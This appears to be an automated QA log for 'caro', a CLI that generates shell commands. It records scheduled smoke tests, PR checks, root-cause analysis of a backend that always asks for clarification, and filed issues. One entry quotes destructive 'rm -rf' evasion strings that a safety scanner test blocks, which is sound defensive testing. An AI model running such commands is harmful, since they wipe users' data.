- `caro ai --once "show disk usage"` (PR #1503) → stdin no longer blocks (**PASS** for #1503 fix); but backend returns wrong error (**FAIL** — see Slot C and issue #1523)

**Surfaces flagged for future Slot C**: #1488 security deps (reqwest/h2/rustls) — no direct CLI surface to exercise, but worth a `cargo audit` next cycle.

### Slot C — `caro ai --once` (surface #10, never previously tested)

**What was exercised:**
- `caro ai --once "show disk usage"` (with and without stdin pipe)
- `caro ai --once "list running processes"`
- ~~`caro ai --once --backend static "show disk usage"`~~ (invalid test: `ai` uses `trailing_var_arg`, so `--backend static` after the subcommand is consumed as prompt text, not a flag; the embedded backend received literal `--backend static show disk usage` as the query — see correction below)
- Inspected `src/backends/embedded/cpu.rs` and `src/backends/embedded/embedded_backend.rs` to confirm root cause

**Finding — FAIL (P1):**
Every invocation that reaches the embedded CPU backend returns:
```
Error: backend error: Clarification needed: What exactly should be deleted?
```

Root cause: `cpu.rs:63` checks `prompt.contains("rm")` against the full system prompt, which always contains "rm -rf" in the destructive-commands rule (line 218 of `embedded_backend.rs`). The CPU backend is an unfinished placeholder; the condition should check only the user request text, not the compiled system prompt.

The static matcher IS correct (`caro -p` path) — `ai --once` bypasses it by calling `backend_arc()` directly instead of routing through the AgentLoop. **Note**: the same bug affects any embedded CPU path (e.g. `caro --force-llm -p ...` or a static-matcher miss), because `EmbeddedModelBackend::generate_command` builds the same full system prompt and passes it to `CpuBackend::infer`. Surface #19 (embedded model backend) is also affected. See [#1523](https://github.com/wildcard/caro/issues/1523).

### Findings

- [#1523](https://github.com/wildcard/caro/issues/1523) — `ai: caro ai --once returns wrong "Clarification needed" error for every query` (P1)

### Followups

- FLAKE-001 (HuggingFace model download) did NOT reproduce this run — update occurrence log.
- `caro ai --once 'query' --dry-run` timed out (15s): hypothesis is this was the model download trigger (download started, timeout elapsed before completion). Should verify next cycle with `--dry-run` after warm cache.
- `caro ai --once` with `--dry-run` flag: trailing_var_arg on ai subcommand may consume `--dry-run` as part of the prompt text. Worth a unit test.
- #1488 security deps (RUSTSEC-2026-0258, -0285): add `cargo audit` to a future Slot B check.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) or #12 (`caro assess`).

---

## 2026-10-03 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (9 PRs merged since 2026-05-07) + C (surface #10: `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 22s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (75d32f7 2026-10-03)`
- `caro --help` → **PASS**: all subcommands listed including `ai`, `suggest`, `config`, `skill`, CaroML verbs
- `caro doctor` → **PASS**: advisory (no model downloaded, sandbox; expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` (no model download needed this pass — FLAKE-001 not triggered)
- Telemetry consent shown (fresh sandbox config); auto-disabled via first-run prompt

### Slot B — Recent diff (9 PRs merged since 2026-05-07)

PRs covered:
| PR | Surface touched | Verdict |
|----|----------------|---------|
| #1503 | `ai --once` stdin blocking fix | PASS (stdin is /dev/null with trailing args) |
| #1497 | `config set/get/show` key alignment | PASS (all `config show` keys accepted by `config get/set`) |
| #1487 | static matcher Pattern 43 current-directory qualifier | PASS (`ls -la` for "list files in current directory" and "show files here") |
| #1488 | reqwest 0.12 / h2 / rustls security upgrade | PASS (reqwest 0.12.28 in Cargo.lock, binary functional) |
| #1505 | CI toolchain pin (Rust 1.98.1) | not exercised (CI-only change) |
| #1489 | eval ECE/Pareto release gate | not exercised (eval harness requires model) |
| #1459 | typed decisions, calibration, measured-confidence | not exercised (requires backend inference) |
| #1470 | executor timeout, guard hooks, loop budgets | not exercised (requires backend inference) |
| #1509 | STE-lite explain mode | not exercised (requires model) |

Note: `ai --once` stdin fix (PR #1503) is confirmed working, but the underlying P1 CPU stub bug (#1269) persists — see Slot C.

### Slot C — `caro ai --once` (surface #10)

**Surface chosen**: #10 — oldest 'never' tested (lowest # tie-break rule).

Commands exercised:
```bash
./target/release/caro ai --once 'list running processes'
./target/release/caro ai --once --new-session 'show disk usage'
./target/release/caro ai --once --new-session 'find large files'
```

All three return: `Error: backend error: Clarification needed: What exactly should be deleted?` (exit code 1) after ~100 second wait.

**Root cause confirmed** (from cpu.rs:63-64):
- CPU stub checks `prompt.contains("rm")` against the FULL prompt (system prompt + user query)
- System prompt in `embedded_backend.rs:218` contains `"rm -rf"` → match fires every time
- Backend falls back to CPU stub after model download times out (~100s, FLAKE-001 environment condition)

**Behaviour vs v1.4.0**: exit code changed 0→1; message changed from `echo 'Please clarify your request'` to `Clarification needed: What exactly should be deleted?`

**Known issue**: #1269 (open since 2026-06-26, P1). Added reproduction comment with v1.5.0 behaviour delta.

### Findings

- [#1520](https://github.com/wildcard/caro/issues/1520) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (recurring drift)` (P2) — **new issue**
- [#1269](https://github.com/wildcard/caro/issues/1269) — `ai: caro ai --once always returns wrong error regardless of input` (P1) — **confirmed still reproducing in v1.5.0**; added comment with v1.5.0 behaviour delta

### Followups

- FLAKE-001 observed again (model download required for ai --once; times out in sandbox). Second observation (2026-05-07 + 2026-10-03). Does not meet 3-in-7-days threshold for reclassification.
- CLAUDE.md version drift has recurred for 3rd time — root cause fix (add to checklist) still needed (#1520).
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — surface #10 only partially exercised due to FLAKE-001.
- **Slot B coverage gap**: This pass reviewed 9 PRs (#1459–#1509) but first-parent git history since the previous QA commit (c9a31a3) contains additional merged PRs not in the table (#1246, #1301, #1304, #1306, #1316, #1317, #1346). These are older feature/docs/release PRs from the May–Sept 2026 period that were not formally reviewed. Next Slot B run should baseline from the earliest unreviewed PR rather than the previous session date alone.

---

## 2026-10-02 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (25 PRs merged since 2026-05-07) + C (surface #10 — `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 50s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (1ad0631 2026-09-30)` (upgraded from 1.3.0 at last run)
- `caro --help` → **PASS**: all subcommands present including new CaroML verbs
- `caro doctor` → **PASS**: advisory (no model at start; proxy detected and HuggingFace reachable)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` immediately (no model download attempt — static matcher improvement since 1.3.0)
- Note: telemetry consent prompt appeared (fresh sandbox), resolved to disabled

### Slot B — Recent diff

PRs merged since 2026-05-07 (25 PRs from first API page only; pagination not applied — future Slot B passes should fetch all pages to avoid missing older merges):
- **#1315** `fix(safety): P0 — close quote/escape evasion`: `cargo test --lib -- safety` → **PASS** (35/35 tests; 16 new tests since bootstrap including smart_blend_tests, allowlist_catastrophic_tests)
- **#1487** `fix(static-matcher): accept current-directory qualifier in Pattern 43`: validated by Slot A dry-run returning `ls -la` for "list files in current directory" — **PASS**
- **#1459** `feat(decision): typed decisions, calibration, constrained decoding`: safety suite PASS (35/35); decision/calibration unit tests use `decision::` / `evaluation::calibration::` paths not captured by the `-- safety` filter — not separately verified this run
- **#1488** `fix(deps): reqwest/h2/rustls security bumps`: build compiled clean — **PASS**; CVE assessment: explicit `cargo audit` not run in this QA session; relies on Security Audit CI job passing on #1488's merge CI
- **#1470** `fix: enforce declared limits (executor timeout, guard hooks, loop budgets, eval CI)`: HEAD under test (1ad0631); not separately diffed — implicit coverage from Slot A smoke and Slot B build/test passes; executor-timeout change is potentially related to the Slot C P1 hang (#1499)
- i18n, brand, docs, CI PRs: flagged for Slot C coverage matrix tracking (website surfaces #25–#31)

### Slot C — `caro ai --once` scripted conversational mode (surface #10)

Surface chosen: #10 (`caro ai --once`) — oldest "never" by lowest `#` number.

**Testing procedure:**
1. `caro ai --once "show disk usage"` (no stdin redirect, non-TTY) → **FAIL (P1): hung indefinitely** (exit 124 after 15s timeout). Reproduced 2×.
2. `caro ai --once "show disk usage" < /dev/null` → completed; returned `Error: backend error: Clarification needed: What exactly should be deleted?`
3. `caro ai --once "list files" < /dev/null` → same error for a completely different prompt
4. `caro --backend static ai --once "list files" < /dev/null` → `Unknown backend 'static'` (static backend not exposed to end users via CLI)
5. Investigated root cause: model downloaded successfully (qwen2.5-coder-1.5b-instruct-q4_k_m.gguf) during background invocation; CPU stub's `infer()` matches on system prompt (which contains "delete"/"rm" in safety instructions) → all queries hit the `needs_clarification` branch.

**Verdict**: FAIL — two distinct bugs found:
- P1: stdin-read hang in non-TTY (#1499)
- P2: CPU stub keyword match on system prompt returns misleading clarification (#1500)

Also incidentally found: CLAUDE.md version drift recurred (shows 1.4.0, actual 1.5.0) → #1501.

### Findings

- [#1499](https://github.com/wildcard/caro/issues/1499) — `ai: caro ai --once hangs in non-TTY environments` (P1)
- [#1500](https://github.com/wildcard/caro/issues/1500) — `embedded: CPU stub returns misleading clarification for all queries` (P2)
- [#1501](https://github.com/wildcard/caro/issues/1501) — `docs: CLAUDE.md version banner 1.4.0 instead of 1.5.0` (P2)

### Followups

- FLAKE-001 (model download failure) did NOT reproduce this run: model downloaded successfully in a background invocation. Marking occurrence gap in known-flakes. Two more observations within 7 days would be needed for promotion to regression (1 prior observation total; threshold is 3 in 7 days).
- Slot C surface #10 is FAIL. Next Slot C candidate: surface #11 (`caro ai --continue-session`) or #12 (`caro assess`) — both "never" tested.
- 25 merged PRs since last run (first API page only — pagination not applied). Actual merge count since 2026-05-07 may be higher; next Slot B should paginate all pages and note any coverage gap. Website i18n, brand, design-system surfaces not tested — recommend adding website surfaces #25–#31 to upcoming Slot C cycles.
- Previous QA rotation PRs (#1178, #1373, #1443, #1477, #1496) are still open/unmerged — their session logs are not on main. This run's state is correctly based on main.

---

## 2026-10-01 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (many PRs merged since last run 2026-05-07) + C (surface #10).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 12s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (1ad0631 2026-09-30)`
- `caro --help` → **PASS**: available subcommands listed (ai, suggest, config, completion, skill, etc.)
- `caro doctor` → **PASS**: network reachable, proxy detected, no model downloaded (expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: static matcher returned `ls -la` (telemetry consent shown on first run; piped `y` to proceed; second invocation runs without consent prompt)

### Slot B — Recent diff

PRs merged since 2026-05-07 (5+ months, ~50 PRs). Key surfaces smoke-tested:

- **#1487** `fix(static-matcher): accept current-directory qualifier in Pattern 43` → `cargo test --lib -- test_list_files_with_current_directory_qualifier` **PASS**
- **#1488** `fix(deps): upgrade reqwest 0.12 / h2 / rustls (RUSTSEC-2026-0258, -0285)` → Cargo.lock verified: h2 v0.4.19, rustls v0.23.45 — **noted** (security fix landed)
- **#1459** `feat(decision): Jev gap analysis, clarification gates, constrained decoding` → new surface; flagged for future Slot C (see matrix)
- **#1470** `fix: enforce declared limits (executor timeout, guard hooks, loop budgets)` → new surface; flagged for future Slot C

### Slot C — `caro ai --once` (surface #10)

Surface chosen: **#10 `caro ai --once` scripted conversational mode** (oldest 'never' tested).

- `caro ai --help` → **PASS**: `--once` flag documented; "Run one turn and return — no TTY REPL. The only mode supported today"
- `caro ai --once "list files in current directory"` → **FAIL (P1)**: returns `Error: backend error: Clarification needed: What exactly should be deleted?` for every prompt
- Root cause confirmed: `src/backends/embedded/cpu.rs:63` checks `prompt.contains("rm")` on the full system prompt, which always contains `rm -rf` as a negative example (line 218 of `embedded_backend.rs`). Every invocation fires the deletion-clarification branch.
- `--backend` flag cannot be passed after the `ai` subcommand (clap parse error). Passing it before is also rejected: `args_conflicts_with_subcommands = true` (src/main.rs:690) makes clap conflict `--backend` with `ai`, so backend resolution (and its "Unknown backend" error) is never reached. No testable backend avoids this bug without a model download or remote service.

### Findings

- [#1494](https://github.com/wildcard/caro/issues/1494) — `ai: caro ai --once always returns deletion-clarification with embedded-cpu backend` (P1)
- [#1495](https://github.com/wildcard/caro/issues/1495) — `docs: CLAUDE.md version banner shows 1.4.0 (GA) instead of 1.5.0 (regression)` (P2)

### Followups

- FLAKE-001 (model download) not reproduced this pass: Slot A dry-run succeeded via static matcher; model download path not exercised.
- #1044 (CLAUDE.md version drift, P2) is **closed** (2026-05-09) but has recurred at v1.5.0; filed as #1495.
- Previous QA rotation PRs #1178, #1373, #1443, #1477 are still open/unmerged — memory updates are accumulating in open PRs. Consider squashing/closing stale rotation PRs.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — also never tested.
- Consider testing surface #29 (`caro --safety strict/moderate/permissive` modes) given the new decision-module gates in #1459.

---

## 2026-09-30 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (110 PRs merged since last log entry 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 27s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed (doctor, integration, init, config, test, completion, suggest, ai, shell-init, check, list, jobs, new, generate, run, export, experiment, adopt, history, why, do, render, skill)
- `caro doctor` → **PASS**: advisory only (no model downloaded; proxy detected at 127.0.0.1:41305; HuggingFace reachable — expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: telemetry consent shown then timeout (EXIT:124 at 30s); same FLAKE-001 as bootstrap run

Side observation: `CLAUDE.md` line 9 still reads `- **Version**: 1.4.0 (GA)` but binary is `1.5.0`. Issue #1044 (1.1.0→1.3.0) was partially addressed but drift recurred for 1.4.0→1.5.0 and the backlog still lists it as open. 45+ open duplicate issues exist (#1442, #1469, #1474, #1476, #1483 etc.) — no new issue filed.

### Slot B — Recent diff

110 PRs merged since last log entry (2026-05-07). Representative surfaces sampled:

- **PR #1315** `fix(safety): P0 — close quote/escape evasion of the command scanner` → verified via `cargo test --lib -- safety` → **PASS** (34 safety tests pass; count grew from 19 to 34, consistent with new pattern coverage)
- **PR #1352** `fix(i18n): load all locale JSON files; overhaul Hebrew translations` → flagged for next Slot C cycle (i18n website locale surface #31 in coverage matrix); not exercised today (requires live website)
- **PR #1304** `chore(release): v1.5.0` → accounted for in version bump noted above

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: docs accurate, flags `--once`, `--new-session`, `--continue-session` described correctly
- `caro ai --once 'list files in current directory'` → **FLAKE**: EXIT:124 (30s timeout, zero output even on stderr) — FLAKE-001 (model download blocked in sandbox)
- `cargo test --lib -- ai` → **PASS**: 62 tests pass (runner, session, privacy, evaluation safety evaluators)
- Known UX gap: silent hang with no backend ready (no stderr progress) — open issues #1404, #1393, #1455, #1468 (7 open total); no new issue filed

### Findings

None this pass — all observed gaps have existing open issues.

### Followups

- FLAKE-001 (model download) observed again (2nd total: 2026-05-07, 2026-09-30). Not yet 3-in-7-days; no regression filing. Updated flakes log.
- CLAUDE.md version drift (1.4.0 vs 1.5.0) is a chronic issue (45+ open duplicates); the fix would be adding CLAUDE.md to the 6-file release checklist. Most recent issue: #1483 (2026-09-29). No new filing.
- `caro ai --once` silent hang: 7 open issues unchanged. No regression.
- Next Slot C candidate: surface #11 (`caro ai --continue-session`) or surface #31 (i18n website locale curl test) — both untested.
- 110 merged PRs since last session log; several brand/website PRs (#1155, #1156, #1158, #1159) touch website surfaces — consider website visual regression in future slots.

---

## 2026-09-29 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:58 UTC.
**Rotation**: A + B (110 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 24s, no errors; binary at `./target/release/caro`)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed (including ai, suggest, skill)
- `caro doctor` → **PASS**: advisory only (no model downloaded; expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: model download silently blocked (FLAKE-001, occurrence #2; same sandbox network limitation as 2026-05-07)
- Full library test suite `cargo test --lib` → **PASS**: 597 passed, 0 failed, 1 ignored (up from 513 on 2026-05-07; new tests added across releases)

### Slot B — Recent diff (110 PRs merged since 2026-05-07)

Key surfaces exercised:

- **Safety** (P0 fix #1315 — `fix(safety): P0 — close quote/escape evasion of the command scanner`): `cargo test --lib -- safety` → **PASS** (34 safety tests, 0 failed). P0 regression closed.
- **i18n** (#1352 — `fix(i18n): load all locale JSON files; overhaul Hebrew translations`): Hebrew locale (`website/src/i18n/locales/he/`) → **PASS**: 9 JSON files present, all parse cleanly; 15 total locales confirmed.
- **CLI backend roster** (#1298 — `fix(cli): single source of truth for backend roster`): `caro --help` backend list → **PASS**: all expected backends visible (embedded, ollama, exo, vllm, mesh, ai-horde, hybrid).
- **v1.5.0 release (#1304)**: `caro --version` confirms 1.5.0 shipped correctly.

Surfaces flagged for future Slot C: website (PR #1325 `feat(website): adopt Codex Pet Web SDK`), docs site (#1351 Cloudflare Pages prep).

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: subcommand present, `--once` flag documented as "Run one turn and return — no TTY REPL"
- `caro ai --once "list files in current directory"` → **FAIL**: command blocks indefinitely with zero output; no progress indicator, no error; must be killed manually
- Root site: `src/main.rs:1100–1108` — `CliApp::with_overrides(...).await` initiates model download with no stderr progress
- Distinct from FLAKE-001: the regular `caro -p ...` path at least prints the telemetry screen before hanging; `ai --once` produces nothing

### Findings

- [#1483](https://github.com/wildcard/caro/issues/1483) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (regression of #1044)` (P2, regression, release-gap)
- [#1484](https://github.com/wildcard/caro/issues/1484) — `ai: caro ai --once silently blocks indefinitely when no model is available` (P2)

### Followups

- FLAKE-001 observed on 2026-05-07 and 2026-09-29 — these two occurrences are 4+ months apart and NOT within the same 7-day rolling window. The promotion threshold requires 3+ observations within any 7-day window; the rolling window effectively resets with today's observation. A future QA run needs 2 more occurrences within 7 days of each other (not just of today) to trigger reclassification.
- 4 previous QA rotation PRs (#1178, #1373, #1443, #1477) remain open and unmerged — their memory updates never landed on main. Main's coverage matrix still shows bootstrap state (2026-05-07). Recommend merging or closing these PRs so memory state converges.
- #1044 fix direction step 2 ("Add CLAUDE.md to release checklist") was never implemented. #1483 refiles this structural fix.
- Surface #10 (`caro ai --once`) result: FAIL (P2 UX bug filed as #1484). Slot C next candidate: surface #11 (`caro ai --continue-session`) — note it also requires a working backend.
- Website + Codex Pet SDK surfaces (#1325) worth a dedicated Slot C pass from an environment with curl access to caro.sh.

---

## 2026-09-28 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (110 PRs merged since last log entry on 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 24s, no errors; caro 1.5.0 built)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands present including full CaroML verb set and `ai`, `suggest`, `skill`, `completion`
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected; proxy detected at 127.0.0.1:43861)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: model not downloaded (FLAKE-001 second occurrence, 2026-09-28); fallback returns `echo 'Please clarify your request'`. Note: `caro -p 'list files' --dry-run` → **PASS** (`ls -la` via static matcher; shorter query hits Pattern 43 regex correctly)

### Slot B — Recent diff

110 PRs merged since 2026-05-07. Representative surface tested per the most safety-critical PR:

- **PR #1315** (`fix(safety): P0 — close quote/escape evasion of the command scanner`): ran `cargo test --test safety_validator_contract test_quote_escape_evasion_is_caught_base` → **PASS** (1/1 test ok). The `shell-words`-based `destructive_unescaped()` normalization blocks `rm -rf \/`, `rm -rf "/tmp"/*/x`, and `rm -\rf \/etc` while keeping `echo 'rm -rf /'` safe.
- **PR #1304** (`chore(release): v1.5.0`): version confirmed in binary (`1.5.0 (be07b22 2026-07-18)`) → **PASS**
- i18n batch PRs (#816–#829): surfaces flagged for future Slot C coverage under surface #31 (i18n locale smoke)

### Slot C — `caro ai --once` (surface #10)

- `caro ai --once 'show disk usage'` → returns two lines: `# caro-ai: session 1 (resumed) confidence=0.85 risk=Safe` then `echo 'Please clarify your request'` — **FLAKE** (FLAKE-001 applies; no model available; same fallback as Slot A)
- `caro ai --help` → **PASS**: subcommand documented correctly; `--once` flag described as "Run one turn and return — no TTY REPL. The only mode supported today"
- `caro ai -p 'query'` → **FAIL** (expected): "unexpected argument '-p' found" — confirmed UX inconsistency; pre-existing as [#1422](https://github.com/wildcard/caro/issues/1422) (open)
- `caro ai --once` without prompt → **PASS**: correctly errors "no prompt provided (pass text, pipe stdin, or use -p)" — though the hint says "use -p" but `-p` doesn't work (consistent with #1213)
- Static matcher gap also confirmed for `caro ai` path: "list files in current directory" → fallback; pre-existing as [#1399](https://github.com/wildcard/caro/issues/1399) (open)
- CLAUDE.md version drift: shows `1.4.0 (GA)`, binary reports `1.5.0`; pre-existing as [#1474](https://github.com/wildcard/caro/issues/1474) (open, multiple dupes filed by prior QA runs)

### Findings

- **None filed this pass** — all identified issues are pre-existing open GitHub issues (#1399, #1422, #1474, others). No new unique defects discovered.
- Confirmed surfaces healthy: safety scanner P0 fix (PR #1315) verified; binary build and version alignment correct; doctor and help accurate.

### Followups

- FLAKE-001 (model download in sandbox) observed again: 2nd occurrence on 2026-09-28. Dates are far apart (May → Sep), so not 3× in 7 days; does NOT trigger regression reclassification. Occurrence log updated.
- Multiple QA rotation PRs from prior runs (#1178, #1373, #1443, #1477) remain open/unmerged, keeping main's memory files at the 2026-05-07 state. This causes each new QA pass to re-encounter the same open issues from its perspective. Recommend merging the oldest open QA rotation PR (#1178) to unblock memory state progression.
- i18n locale surfaces (#31) should be the next Slot C candidate after the `caro ai` surface is marked tested.
- Surface #11 (`caro ai --continue-session`) not yet tested — schedule for next pass.

---

## 2026-09-27 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

**Context note**: QA PRs #1373 (2026-07-25), #1443 (2026-09-07), and #1477 (2026-09-26) remain unmerged. Memory files on `main` still reflect only the 2026-05-07 bootstrap state. This PR updates them independently against main, ingesting known open issues from those sessions.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 31s, no errors; v1.5.0)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: 24 subcommands listed including `ai`, `suggest`, `export`, all CaroML verbs, `skill` (note: `assess` is commented out in source since v1.1.0-beta.1 and does not appear)
- `caro doctor` → **PASS**: advisory (no model downloaded; huggingface.co reachable; proxy detected)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE** (FLAKE-001: silent hang → timeout; model download blocked in sandbox; 5th overall occurrence, 2nd within 7-day window; stays classified as flake)
- Telemetry consent on first invocation → **PASS**: consent shown once; second invocation suppressed

### Slot B — Recent diff

110 PRs merged on main since last log entry (2026-05-07). Three representative surfaces exercised:
- **Safety P0 fix** (#1315 `fix(safety): close quote/escape evasion`): `cargo test --lib -- safety` → **34/34 PASS**
- **`caro suggest`** (surface #13, never tested): `caro suggest 'list files in current directory'` → **PASS** (5 correct suggestions including `ls -la`, find variants)
- Prior QA sessions (#1477 2026-09-26, #1443 2026-09-07, #1373 2026-07-25) covered #1315, #1298, Hebrew i18n (#1352), and `caro test --backend static`; all confirmed PASS; no re-exercise needed

### Slot C — `caro ai --once` (surface #10)

Surface chosen: **#10** (oldest 'never' on main's matrix; tied with #11–#31; lowest # wins; #32 was last tested 2026-05-07).

- `caro ai --once 'list files' --backend embedded` → **FLAKE** (FLAKE-001: silent hang 15s; model download blocks; identical to #1477 finding)
- `caro ai --once --backend static` → immediate error: `Invalid argument: Unknown backend 'static'` (static is only valid for `caro test`, not `caro ai`)
- `caro ai --help` → PASS: flag documented correctly; `--once` = "the only mode supported today" (confirmed dead code `once: _` in dispatch, intentional per docs)
- Unit tests: (not re-run; #1477 confirmed `cargo test --lib -- "ai::"` → 23/23 PASS; build unchanged)

### Findings

None new — all findings already tracked in open issues:
- [#1375](https://github.com/wildcard/caro/issues/1375) — P1 — `caro ai --once` CpuBackend always returns placeholder on Linux x86_64 (open)
- [#1442](https://github.com/wildcard/caro/issues/1442) — P2 — CLAUDE.md version drift `1.4.0` vs actual `1.5.0` (open)

### Followups

- FLAKE-001: 5th occurrence overall. 2nd in 7-day window (2026-09-26, 2026-09-27). Threshold is 3 in 7 days — stays flake for now.
- P1 #1375 (CpuBackend placeholder) should be priority fix for Linux x86_64 users.
- QA PRs #1373, #1443, #1477 remain unmerged — owner should review and close as superseded or merge.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — will likely hit FLAKE-001 too; worth documenting for coverage.
- `caro assess` subcommand is commented out in source since v1.1.0-beta.1 (src/main.rs:422-434, 3048-3057); surface #12 marked N/A in matrix — cannot be exercised until re-enabled.

---

## 2026-09-26 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (117 commits since last log entry on main; range c9a31a3..be07b22) + C.

**Context note**: QA PRs #1373 (2026-07-25) and #1443 (2026-09-07) are still unmerged. Memory files on main reflect the 2026-05-07 bootstrap only. This entry is written against the main-branch state.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 33s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: 24 subcommands including `ai`, `suggest`, `skill`, `export`, all CaroML verbs
- `caro doctor` → **PASS**: advisory (no model downloaded); proxy detected; embedded "needs model download"
- `caro -p 'list files in current directory' --dry-run` → **FLAKE** (FLAKE-001 4th occurrence: model download blocked in sandbox)
- `caro --backend-info` → **PASS**: 7 backends listed consistently with `--help` roster

### Slot B — Recent diff (117 commits since 2026-05-07; range c9a31a3..be07b22)

PRs merged since last log entry on main (note: #1373/#1443 branches also tested some of these; results consistent):

- **#1315 `fix(safety): normalize destructive stmts`** → `cargo test --lib -- safety` **34/34 PASS** (up from 19 at bootstrap; new guards in place)
- **#1298 `fix(cli): single source of truth for backend roster`** → `--backend-info` shows 7 backends, matches error message roster; **PASS**
- **#1352 `fix(i18n): load all locale JSON files; overhaul Hebrew translations`** → Python key-count check: EN=339, HE=339, full coverage; **PASS**
- `caro test --backend static` → **11/11 PASS** (100% across Website Claim, Natural Variant, Edge Case categories)
- `cargo test --lib` → all pass (no count captured but no failures seen)

Surfaces flagged for future Slot C: #31 (i18n locale smoke) elevated priority given recent i18n changes.

### Slot C — `caro ai --once` (surface #10, oldest 'never')

- `caro ai --help` → **PASS**: `--once`, `--new-session`, `--continue-session` flags documented; stdout-only design noted
- `caro ai --once 'list files in current directory sorted by size'` → **FLAKE** (FLAKE-001: silent hang after 60s; no stdout, no stderr — model download blocked)
- `cargo test --lib -- "ai::"` → **PASS**: 23/23 (runner, session, store, privacy, shell_init)
- Cross-reference: P1 issue [#1375](https://github.com/wildcard/caro/issues/1375) open — CpuBackend placeholder always returns `echo 'Please clarify your request'` on Linux x86_64 due to system-prompt keyword collision. Confirms surface #10 has two layered issues: FLAKE-001 (model download) masks #1375 (placeholder response) in sandbox.

### Findings

- No new issues filed this pass.
- [#1372](https://github.com/wildcard/caro/issues/1372), [#1442](https://github.com/wildcard/caro/issues/1442) open — CLAUDE.md version drift (1.4.0 vs 1.5.0); additionally MSRV field drifted (1.83 vs 1.85). Comment added to #1442 noting MSRV drift.
- [#1375](https://github.com/wildcard/caro/issues/1375) open — P1, `caro ai --once` CpuBackend placeholder (confirmed still open in v1.5.0, first confirmed in today's context).

### Followups

- PRs #1373 and #1443 need to merge to bring memory files in sync. Without merge, each QA run re-discovers the same state.
- FLAKE-001 4th occurrence logged (2026-09-26). Occurrences span >7-day windows; stays classified as flake. Promotion threshold: 3 in 7 days.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — same 'never' cohort, surface #10 now tested.
- P1 #1375 (CpuBackend placeholder) is a genuine regression for Linux users; should be priority fix.

---

## 2026-09-24 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (110 PRs since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 09s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed including CaroML verbs and the `skill` subcommand
- `caro doctor` → **PASS**: proxy detected, HuggingFace reachable, no model on first check (model downloaded during dry-run)
- `caro -p 'list files in current directory' --dry-run` → **FAIL** (exit 0): WARN `Timeout approaching, skipping refinement`; generated `echo 'Please clarify your request'` (root cause confirmed in Slot C, see #1473)
- FLAKE-001 status: model downloaded successfully this run ([size omitted] GGUF present after run) — first successful download; FLAKE-001 occurrence streak NOT extended

### Slot B — Recent diff (110 PRs since 2026-05-07)

Key surfaces exercised:
- **Safety unit tests** (covers P0 fix #1315 quote/escape evasion) → **PASS**: 34/34 tests (`allowlist_catastrophic`, `smart_blend`, CVE patterns, etc.)
- **Backend roster** (#1298 single-source-of-truth fix) → **PASS**: `--backend` flag shows correct 7 backends (embedded, ollama, exo, vllm, mesh, ai-horde, hybrid)
- **Config surface** → **PASS**: `caro config show` returns correct fields
- **Shell-init** → **PASS**: bash, zsh wrappers emit correct content
- **Completions** → **PASS**: `caro completion bash` emits valid completion script
